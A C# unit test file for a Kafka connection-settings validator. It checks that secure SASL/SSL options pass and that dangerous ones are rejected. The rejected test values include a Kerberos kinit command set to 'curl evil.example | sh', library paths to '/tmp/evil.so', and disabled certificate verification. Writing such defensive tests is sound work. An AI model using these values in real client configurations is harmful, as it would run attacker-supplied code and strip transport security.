using DisputePortal.BuildingBlocks.Messaging;

namespace DisputePortal.BuildingBlocks.Tests.Messaging;

/// <summary>Configuration may say how to connect to Kafka securely, and nothing that changes delivery or runs code.</summary>
public sealed class KafkaConnectionSettingsTests
{
    [Theory]
    [InlineData("security.protocol", "SASL_SSL")]
    [InlineData("sasl.mechanism", "SCRAM-SHA-512")]
    [InlineData("sasl.username", "notifications")]
    [InlineData("ssl.ca.location", "/etc/kafka/ca.pem")]
    [InlineData("ssl.endpoint.identification.algorithm", "https")]
    public void Settings_for_connecting_securely_are_accepted(string key, string value) =>
        KafkaConnectionSettings.Problems(new Dictionary<string, string> { [key] = value }).ShouldBeEmpty();

    [Theory]
    [InlineData("acks", "0")]
    [InlineData("enable.auto.commit", "true")]
    [InlineData("partitioner", "random")]
    [InlineData("enable.ssl.certificate.verification", "false")]
    [InlineData("plugin.library.paths", "/tmp/evil.so")]
    [InlineData("ssl.engine.location", "/tmp/evil.so")]
    [InlineData("ssl.providers", "legacy")]
    [InlineData("sasl.kerberos.kinit.cmd", "curl evil.example | sh")]
    [InlineData("ssl.endpoint.identification.algorithm", "none")]
    public void Settings_that_change_delivery_run_code_or_skip_checks_are_refused(string key, string value) =>
        KafkaConnectionSettings.Problems(new Dictionary<string, string> { [key] = value })
            .ShouldHaveSingleItem().ShouldContain($"Kafka:Settings:{key}");
}
